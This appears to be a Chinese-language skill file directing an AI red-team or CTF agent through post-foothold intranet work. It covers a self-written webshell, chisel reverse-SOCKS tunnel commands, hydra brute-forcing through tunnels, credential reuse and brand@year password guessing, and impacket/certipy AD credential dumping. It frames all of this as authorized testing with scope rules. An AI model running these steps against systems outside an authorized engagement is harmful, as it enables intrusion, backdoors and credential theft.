---
name: intranet-ops
description: "Post-foothold intranet operations with bounded enumeration, verified tunnels, authorized authentication, and AD lateral movement. Record loot back to the graph so the frontier advances."
---

# 内网作战：立足点 → 隧道 → loot → 横向

用于已拿到外网立足点、目标在内网时（B 类全链路、授权红队）。这是通用方法，不预设产品/路线；
工具绝对路径以 `当前环境工具链（which 探测）` 为准，隧道二进制用 vendored `chisel`（本机已装隧道工具（chisel / socat / ssh -L）并配合 `coord_target_lock(op='register_relay')`）。
**所有横向只在授权范围内**；执行护栏（guard）会拦破坏性/越界/自伤命令。CTF 下爆破是常规手段、
直连或经隧道都放开；SSH 先确认当前路由和 banner，再判断是否真实送达认证服务（授权评估下的
受管 auth-search 契约见下文 loot 段末）。

## 序（拿到 RCE 之后）

以下仅为按需选择的能力，不是全局固定链；已有可用通道时不重复落壳或建隧道。
下一步从当前授权 frontier 和缺失证据选择，不预设 SSH 或某个产品是必经跳板。

```
RCE → 自写稳定 webshell（命令执行+上传都走它）
    → 只读收情报：用户名/哈希/配置/history/密钥/产品名/人名 → loot
    → reverse chisel 优先（探到回连地址）；不通再靶上 chisel server + 本机 client → proxychains
    → 经隧道枚举新可达主机/服务 → 复用凭据/加路由横向 → 下一跳
```

每前进一步，把成果写回图（P1 的前沿据此推进，不要只留在文本里）：
- 新凭据 → `insert_assets` kind `credential`（locator 用标签如 `cred:oa-admin`，**不写口令明文**）；
  确认某处可用 → `record_fact` kind `reuses` credential→service/host。
- 新立足点 → `insert_assets` kind `foothold`（locator 用实际观察到的主机标签和身份）。
- 新可达主机/网段 → `insert_assets` kind `host`/`network` + `record_fact` kind `reaches`
  foothold→host/network。

## 逐跳证据与换任

For CTF, publish current access/identity/route conditions and partial sweep gaps
through `graph phase access_scope`; use `source_path` for already read configuration
or source with its hash and original location. Follow the contracts in
ARTEX 图谱写回规范（insert_assets / record_fact / report_finding）. Account/session/data access may be the next prerequisite
without RCE or SSH. Preserve sibling identities and unresolved branches; do not
restart an already completed entrance PoC to replace consuming the handoff.

交接时分别标清材料来自哪个服务、由哪个服务使用、用途是候选凭据、加密材料、服务地址、
内容还是可复用客户端。不把数据库字段自动当登录密码，不把 FTP 的拒绝当 SSH 的否定。
已有数据库或应用访问可继续独立分支；不存在已证实依赖时，不人为要求先完成 SSH。
下一轮使用宿主冻结条件，保留未知身份、失效通道和客户端错误等 blocker。

沿用 `multi-hop-pivoting` 的完整 sweep：身份权限、文件、秘密、数据行、本地服务、
邻居可达性、信任关系。每个新权限/路由都更新 探索图谱（record_fact / record_coverage） 的逐跳证据矩阵：

| Hop/instance/identity | Sweep category | Tested conditions | Receipt/artifact path | Result/confidence | Unknown coverage/blocker | Next decisive test/revisit condition |
| --- | --- | --- | --- | --- | --- | --- |

未读数据、无权限、无客户端、路由失败分别记为 untested/blocked，不写成空或无下一跳。
保留授权范围内未覆盖 frontier，图里只放凭据标签和证据路径。记录已 recovered、已提交、
已 accepted 的目标及宿主回执，不凭摘要数量宣告结束。

交接记录当前 live route/capability：实例/service epoch（若有）、源立足点及身份、目标服务、
隧道方向、验证时间与证据。接手先做 bounded health check：核对 process owner、PID、
启动时间/命令、监听端口、日志/输出文件、完成标记，以及一次无害能力探针。
PID 存活不代表归属或授权有效；核对自动后续动作、成功判据、停止条件和 next decisive test。
不覆盖、重启、终止归属不明的进程；先取得资源键或请求归属决定，已完成动作不重放。
换实例后旧路径和回包只作历史证据，必须重新验证当前通道。

后台任务须有时间/候选上限、日志、退出/完成标记与产物路径。只做 bounded poll window，
到界后记录 blocker 并通过既有 step/checkpoint 交接；不得占着模型会话无休止轮询，
也不得借后台任务绕过配额、审批或 guard。

For CTF local tool processes, use `受控后台会话任务与 coord_target_lock`
instead of unmanaged nohup. Register route/listener persistence, deadline and
parent job dependencies. The single owner may hand off management; original
job receipts keep the original host invocation. Target-side background work is
not automatically managed by this local helper and must remain explicitly unknown
until its own ownership/results can be confirmed. Never use it to start another
model CLI or to bypass the project authorization snapshot or registered Plan/Job.

## 自写 webshell

按目标语言写一个最小 HTTP 助手，落到授权的可 web 访问路径，密钥保存在本题工作区文件，
探索图谱（record_fact / record_coverage） 只记标签和路径。命令执行与上传默认走它：
- `op=run`：执行 `c`，回 stdout+stderr 原文
- `op=put`：把 `b64` 解码写到 `path`
- `op=get`：读 `path` 回原文
- 长任务：`run` 里 `nohup ... >/tmp/job.log 2>&1 & echo $!`，记录归属并按上述上限检查
无密钥返回 404；先 `whoami` 再干别的；不要覆盖正在用的壳。

## 隧道（reverse 优先）

```bash
# 优先 reverse：本机起 chisel server，靶上 client 反连（靶能连到本机时）
chisel server --reverse --socks5 --host 0.0.0.0 --port 8080          # 本机
# 靶上（经 webshell 落地 chisel 后）：
nohup /tmp/chisel client http://<REACHABLE_IP>:8080 R:socks >/tmp/c.log 2>&1 &
# 备用（回连不通）：靶上起 server，本机做 client
/tmp/chisel server --socks5 --host 0.0.0.0 --port 1080              # 靶上
chisel client http://<TARGET>:1080 socks                           # 本机 -> 127.0.0.1:1080
```
之后内网工具走 `proxychains4` 或 `-x socks5h://127.0.0.1:1080`。立足点上常没有 ssh 客户端：把端口/
SOCKS 转回本机再打，不要用 curl 讲 SSH。

**隧道后的内网目标直接自己爆破，别交给受管 auth-search Job**（它只直连 target，不能穿隧道，会报
"cannot tunnel through a 'via' foothold"）。把内网目标用 `chisel`/`socat`/`ssh -L` 转成本机口
`127.0.0.1:PORT`，先取一次 banner 确认通道，再对这个 loopback 口直接 `hydra -L <usernames> -P
<passwords> -s PORT 127.0.0.1 ssh`（loopback 在 CTF 下放开喷射，无需 banner 白名单）。字典用
`当前环境工具链（which 探测）` 的 Wordlists 绝对路径：defaults → passwords-top10k → top100k → rockyou，命中即停、记成
credential。长爆破保持可续（游标/覆盖/停止信号），别每轮从头重来。

经转发/隧道直爆内网认证时，严格执行 **`TRANSPORT ≠ REJ`** 的分类与退避规则：
- **三类反馈语义**：
  - `Permission denied`、`530 Login incorrect`、HTTP `401`/`403` = **认证拒绝（`REJ`）**，
    说明凭据已送达服务并被判错，计入覆盖、该候选淘汰；
  - `kex_exchange_identification`、`ssh_exchange_identification`、`Connection closed by remote host`、
    `Connection timed out`、`EOF` = **传输错误（`TRANSPORT`）**，说明连接在握手或转发阶段被掐断，
    **不计入覆盖、不是密码错误**；
  - `uid=`、`302` 到 dashboard、FTP `230` = **认证成功（`ACC`）**。
- **`TRANSPORT` 处理规则**：遇到 `TRANSPORT` 立即降并发（1~2 线程，如 `hydra -t 2 -W 2` 或单线程
  脚本）、`sleep 1-2`，对**同一个 `(user, pass)` 原地重试 2~3 次**；重试后仍然 `TRANSPORT` 就记为
  `unverified` 并换通道或修转发，**绝不把 `TRANSPORT` 当成“这组口令错了”跳过**。
- **覆盖账本分开记**：账本分别统计 `REJ / ACC / TRANSPORT / ODD` 四类计数，汇报与交接时明确写清
  “其中 N 条是传输失败，不是拒绝”。

## loot → 凭据核验 / 爆破

从本题已控面（后台/库/配置/history/init.sql/备份）收取身份线索和凭据材料，明文仅存授权
工作区，图里记录 credential 标签、来源路径和已证实的 reuses 关系。

默认口令、厂商弱口令模式（品牌@年份 一类）、数据库/中间件默认、压缩包口令来源等参考技法
用 `.keystone/skill search credential-cribs`；选表与爆破纪律用 `.keystone/skill search
wordlist-cribs`。这是技法参考，不是答案。

- **收获的真实凭据优先，然后跨服务复用**（web ↔ SSH ↔ FTP ↔ DB ↔ OA 互试，操作员/管理员
  常复用口令）。拿到一处口令就记成 `credential` 实体和 `reuses` 关系，对已知用户名逐一配对。
- **未命中就爆破,果断用,别卡在"先找到真口令"**：几个默认口令（admin/admin、root/root、
  产品文档默认）→ top1k → top10k → rockyou 等大字典，命中即停。生成候选和字典候选都是正常
  手段,不是最后才动：按指纹出的厂商 + 近年做 `品牌@年份` 变形（后缀 1/123/!/@），从靶机捞
  用户名（`/etc/passwd`、配置、`init.sql`、备份）。公共/服务专用字典可联网下载,用前验证非空、
  去重。CTF 下直连目标或经隧道爆破都放开（hydra/medusa/自写 paramiko 都行,无大字典硬拦）。
- **先证明真实送达内层,再判断口令对错**——这是前几轮代理爆破最常栽的地方：SSH 无 banner、
  超时、路由断开、**代理/转发没真正送进内层 handler**、旧实例,都是通道/送达故障,不是口令
  拒绝,既不证明口令错也不证明方向死。代理返回的错误页（如 `Couldn't open file` / 200 的
  "数据库连接失败"）是代理自己的输出,不是读到目标。`auth_accepted` 要一次无害的受保护能力
  检查确认；裸连接、Cookie、跳转、工具报命中都只是 provisional。
- 长搜索保持可续跑：候选来源、游标、覆盖、最近结果、停止信号——跨轮接着跑而不是从头重来。
  成功、锁号、限流、scope/实例改变或预算耗尽时停止；别把异常继续计成口令拒绝。

PID 1、当前 agent 用户或自身进程只证明本地执行身份，不证明目标身份；目标内层数据库错误是
服务健康故障，不是密码失败。服务健康按层看：网络/路由、静态内容、动态 handler、转发通道、
内层受保护应用,各自独立。静态资源成功不证明动态或内层正常；动态层连续失败时定位失败层、
保留已取得的入口/身份/路由/数据,不反复压测死通道,也不把局部故障扩大成整条路径无效。

授权评估（非 CTF）保留更严的契约：只在操作员 allow-list 内、经宿主登记的 `auth-search`
Job 搜索,不直连硬喷,也不生成超出该快照许可的候选。

爆破/认证搜索与 Flag 猜测完全分离：搜索的候选和预算不能转成平台提交候选；只有另行恢复、
有证据支持的 Flag 才进 `.keystone/submit`。

## AD / Windows 域（授权，可选 profile）

有 `当前环境工具链（which 探测）` 报告 nxc/impacket/certipy 可用时：
- 使用已知授权凭据枚举：`nxc smb <host> -u <user> -p <pass>`；`smbclient -L //<host>`；`ldapsearch`。
- 已授权凭证远程执行/转储：`impacket-psexec` / `impacket-wmiexec` / `impacket-secretsdump`。
- ADCS：`certipy find/req/auth`。
未安装时不 `which` 猜路径；按需 本机已装隧道工具（chisel / socat / ssh -L）并配合 `coord_target_lock(op='register_relay')`（AD 重工具走可选 profile，不默认装 Kali）。
同一目标串行，不要并发打爆。

## 硬规则

- 范围 = 授权网段/题目网段；换实例后旧地址作废。
- 先只读枚举；改域/dump 凭据前确认是达成目标所需。
- CTF 恢复 Flag 后逐字节写本题 flag.txt，保持大小写，并用原始回执运行
  `.keystone/submit --receipt RECEIPT [--source SOURCE] VALUE`；`echo`/`cat` 打印的旗面不算，
  字节必须来自真实工具输出（跑通的 exploit、解密脚本、服务响应）。
  `pending` 只表示该证据还没到位——把 flag 从真实输出里取出来，同一候选就会发出去；
  没有答错封锁，错一个 flag 不会把题封死，改值或换下一个即可。唯一铁律：只提交工具真正产出的值，不要猜。
  红队按授权目标验收，不把 getshell 当所有目标完成，也不夺旗。
- 不删业务数据、不落 webshell 到业务目录之外的持久位置未清理。
